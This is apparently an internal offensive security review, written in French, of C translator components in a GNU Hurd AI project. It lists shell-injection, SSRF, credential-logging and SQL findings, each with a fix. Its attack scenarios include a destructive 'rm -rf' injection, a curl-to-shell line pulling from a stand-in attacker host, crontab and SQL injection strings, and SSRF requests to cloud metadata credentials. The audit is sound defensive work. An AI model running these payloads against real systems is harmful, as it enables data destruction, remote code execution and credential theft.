# Revue de sécurité offensive — Translators Hurd GNU-AI

**Date :** 2026-12-20
**Équipe :** offensive-team
**Périmètre :** `data-base-translator/src/*.c`, `httpfs-translator/src/*.c`, `neuron-translator/src/*.c`, `agent-translator/src/*.c`, `inference-translator/src/*.c`

---

## Résumé exécutif

| Composant | Findings graves (CRITIQUE/ÉLEVÉ) | Findings moyens |
|---|---|---|
| inference-translator | **3** | 2 |
| httpfs-translator | **2** | 1 |
| data-base-translator | **1** | 2 |
| neuron-translator | 0 | 2 |
| agent-translator | 0 | 1 |
| **Total** | **6 graves** | **8 moyens** |

---

## 1. inference-translator/src/cmds.c

### 🔴 CRITIQUE — Injection shell via `system()` dans `cmd_workflow()`
**Fichier:ligne :** `inference-translator/src/cmds.c:3592-3626` (fonction `cmd_workflow`, appel `system(cmd)` ligne 3623)

**Description :** La commande `python3 %s %s %s` est construite avec `snprintf(cmd, sizeof cmd, "python3 %s %s %s", script, sub, q)`. Le paramètre `sub` (sous-commande : `inbox`, `projet`, `casquette`, `url`, `auto`) **n'est jamais échappé**. Le paramètre `arg` (fourni par l'utilisateur via `/inbox`, `/projet`, etc.) n'est échappé que pour les apostrophes simples (`'` → `'\''`), laissant passer tous les autres méta-caractères shell : `;`, `|`, `&&`, `\n`, backticks, `$(...)`, `>`, `<`.

**Scénario d'attaque :** Un utilisateur malveillant saisit dans le REPL inference :
```
/inbox test; rm -rf /home/claire; #
```
Ou :
```
/projet x $(curl http://attaquant.sh/shell.sh | sh)
```
Le shell exécutera la commande injectée avec les privilèges du processus inference (potentiellement root sur Hurd).

**Correctif :** Remplacer `system()` par `execvp()` avec un tableau d'arguments (`argv`), ou à défaut utiliser `shell_quote()` (déjà présent ligne 216) sur **tous** les paramètres interpolés, y compris `sub`. Ne jamais construire de commande shell avec des données utilisateur non échappées.

---

### 🔴 CRITIQUE — Injection shell via `system()` dans `fetch_url_h()`
**Fichier:ligne :** `inference-translator/src/cmds.c:405-427` (fonction `fetch_url_h`, appel `system(cmd)` ligne 427)

**Description :** Bien que `url` soit échappé via `shell_quote(q, sizeof q, url)` (ligne 412), la chaîne `cmd` assemblée contient des commandes fixes (`settrans`, `rm -rf`, `touch`) concaténées avec `FETCH_MOUNT` (macro). Si `FETCH_MOUNT` ou `find_httpfs()` peuvent être influencés par l'environnement, cela devient injectable. De plus, l'URL passée à `shell_quote` provient de `inf_url_valid()` qui accepte n'importe quel hôte (voir §3).

**Scénario d'attaque :** Via une URL contenant des caractères spéciaux mal neutralisés par `shell_quote` (vérifier les limites de taille : `q[2048]`, `cmd[4600]` — un URL très long tronqué pourrait casser le quoting).

**Correctif :** Remplacer par `fork()` + `execvp("settrans", ...)` ; ne jamais passer par un shell intermédiaire.

---

### 🔴 CRITIQUE — Appels `system()` multiples avec paramètres utilisateur
**Fichier:ligne :** `inference-translator/src/cmds.c:2199, 2245, 2371, 3227, 3623, 3910`

**Description :** Plusieurs appels `system()` exécutent des commandes construites avec `snprintf`. Certains utilisent `shell_quote` (lignes 2195, 3224, 3908), d'autres non (ligne 2371 : `snprintf(cmd, ..., "crontab ... %s ...", script, expr, script)` où `expr` et `script` proviennent de chemins construits à partir de `path` et `log` fournis par l'utilisateur).

**Scénario d'attaque :** `/entrainement --cron "x; touch /tmp/pwned; #"` → injection dans la commande crontab.

**Correctif :** Audit systématique de chaque `system()` ; remplacer par `execvp` ou au minimum `shell_quote` sur tous les champs.

---

### 🟡 MOYEN — Validation URL insuffisante (SSRF)
**Fichier:ligne :** `inference-translator/src/text.c:432-448` (`inf_url_valid`)

**Description :** `inf_url_valid()` accepte toute URL commençant par `http://` ou `https://` suivie d'un hôte non vide. Aucune vérification d'IP privée (127.0.0.1, 10.x, 192.168.x, 169.254.x), de localhost, ni de métadonnées cloud (169.254.169.254).

**Scénario d'attaque :** `/fetch http://169.254.169.254/latest/meta-data/` → fuite de credentials cloud. `/fetch http://127.0.0.1:8080/admin` → accès à des services internes.

**Correctif :** Résoudre le nom d'hôte et rejeter les IPs privées/loopback/link-local avant la requête ; ou utiliser `CURLOPT_OPENSOCKETFUNCTION` pour interdire ces plages côté libcurl.

---

### 🟡 MOYEN — Suivi aveugle des redirections
**Fichier:ligne :** `inference-translator/src/cmds.c:274` (via httpfs) et `httpfs-translator/src/http.c:273`

**Description :** `CURLOPT_FOLLOWLOCATION = 1L` avec `MAXREDIRS = 10`. Un serveur externe peut rediriger vers une URL interne (SSRF par redirection).

**Correctif :** Désactiver le suivi automatique ou valider chaque URL de redirection contre la liste des hôtes interdits.

---

## 2. httpfs-translator/src/

### 🔴 CRITIQUE — Absence totale de protection SSRF
**Fichier:ligne :** `httpfs-translator/src/httpfs.c:92-95` (validation URL) + `httpfs-translator/src/http.c:266-274` (requête libcurl)

**Description :** Le translator accepte n'importe quelle URL `http(s)://` sans filtrage d'hôte. `CURLOPT_FOLLOWLOCATION` est activé, `CURLOPT_URL` reçoit l'URL telle quelle. Aucune vérification d'IP privée, loopback, link-local (169.254.0.0/16), ou plage RFC1918.

**Scénario d'attaque :** Un utilisateur monte `settrans -a /web httpfs http://169.254.169.254/latest/meta-data/iam/security-credentials/` et lit `/web/content` pour exfiltrer les credentials cloud. Ou `httpfs http://127.0.0.1:5432/` pour sonder des services internes. Sur Hurd, le translator tourne avec les privilèges de l'utilisateur qui l'a monté — potentiellement root.

**Correctif :** Implémenter une fonction de validation d'URL qui : (1) résout le nom d'hôte, (2) rejette les IPs dans 127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 169.254.0.0/16, ::1, fc00::/7, (3) bloque les redirections vers ces plages via `CURLOPT_OPENSOCKETFUNCTION`.

---

### 🔴 ÉLEVÉ — Redirections suivies sans re-validation
**Fichier:ligne :** `httpfs-translator/src/http.c:273-274`

**Description :** `CURLOPT_FOLLOWLOCATION=1L` + `CURLOPT_MAXREDIRS=10`. Une URL externe peut rediriger vers `http://localhost/` ou une IP interne, contournant toute validation initiale.

**Scénario d'attaque :** `settrans -a /x httpfs http://attaquant.com/` qui répond `302 Location: http://127.0.0.1:6379/` → le translator fait une requête sur Redis interne.

**Correctif :** Utiliser `CURLOPT_REDIR_PROTOCOLS` pour restreindre aux protocoles http/https, et `CURLOPT_OPENSOCKETFUNCTION` pour valider chaque connexion.

---

### 🟡 MOYEN — Pas de limite de taille de réponse pour GET complet
**Fichier:ligne :** `httpfs-translator/src/http.c:304` (`CURLOPT_MAXFILESIZE_LARGE` uniquement pour `HTTP_MODE_META`)

**Description :** Seul le mode META (sonde) cape la taille à 1 Mo. Les GET complets et RANGE n'ont pas de limite → DoS mémoire.

**Correctif :** Appliquer `CURLOPT_MAXFILESIZE_LARGE` à tous les modes avec une limite raisonnable.

---

## 3. data-base-translator/src/

### 🔴 ÉLEVÉ — Fuite du `conninfo` (potentiellement mot de passe) dans les logs debug
**Fichier:ligne :** `data-base-translator/src/storage_pg.c:268-269`

**Description :**
```c
debuglog (DEBUGLOG_DEBUG, "db", "connecting to PostgreSQL",
          "conninfo", pg.conninfo, "tenant_id", tenant_str, NULL);
```
La chaîne `conninfo` (passée via `--conninfo` en ligne de commande, ex: `"dbname=gnuai user=admin password=secret host=db.internal"`) est écrite telle quelle dans le fichier de log debug. Toute personne ayant accès au fichier de log (ou à stderr si `to_stderr=true`) récupère les credentials PostgreSQL.

**Scénario d'attaque :** Un attaquant avec accès lecture au répertoire de logs (souvent world-readable) extrait le mot de passe DB. Sur un système multi-utilisateur Hurd, cela mène au compromis complet de la base.

**Correctif :** Ne jamais logger `conninfo`. Logger uniquement des champs non sensibles (dbname, host sans credentials) ou masquer la partie `password=...`. Utiliser `PQconninfoParse()` pour extraire les champs sûrs.

---

### 🟡 MOYEN — Construction SQL par `snprintf` avec `%ld` (tenant_id)
**Fichier:ligne :** `data-base-translator/src/storage_pg.c:91-102, 313-318, 437-444`

**Description :** Plusieurs requêtes sont construites par concaténation (`snprintf` + `PQexec`) au lieu de paramètres bindés. Actuellement `pg.tenant_id` est un `long` (valeur numérique interne, non contrôlée par l'utilisateur externe), donc pas d'injection directe. Cependant c'est une dette technique dangereuse : toute évolution passant une chaîne utilisateur dans ces `snprintf` créera une injection SQL.

**Scénario d'attaque :** Si un futur refactoring fait passer un `tenant_id` dérivé d'une entrée utilisateur non numérique, injection SQL immédiate (`'; DROP TABLE ...; --`).

**Correctif :** Utiliser systématiquement `PQexecParams` avec paramètres bindés pour toutes les requêtes, y compris les requêtes internes. Ne jamais interpoler de valeur dans le texte SQL.

---

### 🟡 MOYEN — `where_col` interpolé dans le SQL (défense en profondeur insuffisante)
**Fichier:ligne :** `data-base-translator/src/storage_pg.c:887`

**Description :**
```c
off += snprintf (sql + off, sizeof sql - off, " WHERE %s = $1", where_col);
```
`where_col` est validé contre une whitelist dans `contract.c:1685-1698`, donc pas d'injection aujourd'hui. Mais la validation est dans un autre fichier ; si elle est contournée ou modifiée, injection SQL directe.

**Correctif :** Valider `where_col` contre la whitelist **dans** `pg_select` également (défense en profondeur), ou mieux : passer un enum/indice de colonne au lieu d'une chaîne.

---

## 4. neuron-translator/src/

### 🟡 MOYEN — Parsing de fichiers modèle : validation présente mais `layer_offsets`/`weight_offsets` lus du fichier sans cross-check suffisant dans certaines branches
**Fichier:ligne :** `neuron-translator/src/neuron.c:1164-1169, 1225, 1247-1248, 1452-1461, 1548-1550`

**Description :** Le chargeur de modèle `.nn` lit `layer_count`, `layer_offsets[]`, `weight_offsets[]`, `bias_offsets[]` directement depuis le fichier. Les commentaires (lignes 69-86) indiquent que des validations existent (a) layer_count vs MAX_LAYERS, (b) recomputation des totaux, (c) guards NET_MAX_TOTAL_*. Cependant, les offsets individuels (`layer_offsets[i]`) lus du fichier ne semblent pas être validés contre les totaux recalculés dans toutes les branches — un fichier malformé pourrait causer un accès hors limites lors du `fread` ou de l'utilisation ultérieure.

**Scénario d'attaque :** Un attaquant fournit un fichier `.nn` forgé avec des offsets incohérents → lecture mémoire hors tas (heap over-read) ou crash du translator.

**Correctif :** Après lecture des offsets, vérifier `layer_offsets[layer_count-1] + layer_sizes[...] == total_neurons` (idem pour weights/biases) avant toute utilisation ; rejeter le fichier si incohérent.

---

### 🟡 MOYEN — `sscanf` avec `%s` sur buffer de taille fixe
**Fichier:ligne :** `neuron-translator/src/llm-cmd.c:145` (`sscanf(cmd + 4, "%511s %u%n", path, ...)`)

**Description :** Utilisation de `%511s` dans un buffer `path[512]` — la largeur est correcte ici. Cependant d'autres `sscanf` (lignes 127, 215, 247, 257, 293) n'utilisent pas de largeur maximale pour les entiers, ce qui est acceptable pour des types numériques mais risqué si le format évolue.

**Correctif :** Audit complet des `sscanf` ; toujours borner les `%s` avec une largeur maximale.

---

## 5. agent-translator/src/

### 🟡 MOYEN — Échappement JSON incomplet dans `build_agent_cmd`
**Fichier:ligne :** `agent-translator/src/agent-core.c:64-80`

**Description :** L'échappement du prompt pour JSON (lignes 69-75) ne traite que `"` et `\\`. Les caractères de contrôle (\n, \r, \t, \x00-\x1f) ne sont pas échappés, ce qui peut casser le JSON envoyé à l'orchestrateur ou, dans le pire cas, permettre une injection JSON si l'orchestrateur reparse naïvement.

**Scénario d'attaque :** Un prompt contenant un caractère `\x00` ou un saut de ligne brut peut tronquer ou altérer la commande JSON envoyée à `/orchestrate`.

**Correctif :** Utiliser une fonction d'échappement JSON complète (comme `json_escape` déjà présente dans `inference-translator/src/cmds.c:3630+`) qui traite tous les caractères de contrôle.

---

## 6. Synthèse des correctifs prioritaires

| Priorité | Finding | Action |
|---|---|---|
| P0 | Injection shell `cmd_workflow` (cmds.c:3623) | Remplacer `system()` par `execvp()` |
| P0 | SSRF httpfs (httpfs.c:92 + http.c:266) | Filtrer IPs privées/loopback/link-local |
| P1 | Fuite conninfo dans logs (storage_pg.c:268) | Ne jamais logger les credentials |
| P1 | `system()` multiples (cmds.c:427,2199,2371,3227,3910) | Audit + `execvp` ou `shell_quote` systématique |
| P2 | Validation URL faible (text.c:432) | Ajouter filtrage SSRF côté inference aussi |
| P2 | Redirections suivies sans re-validation (http.c:273) | `CURLOPT_OPENSOCKETFUNCTION` |
| P3 | `where_col` dans SQL (storage_pg.c:887) | Défense en profondeur dans `pg_select` |
| P3 | Échappement JSON incomplet (agent-core.c:64) | Échapper tous les caractères de contrôle |

---

*Rapport généré par l'équipe offensive — ne modifie aucun fichier source.*
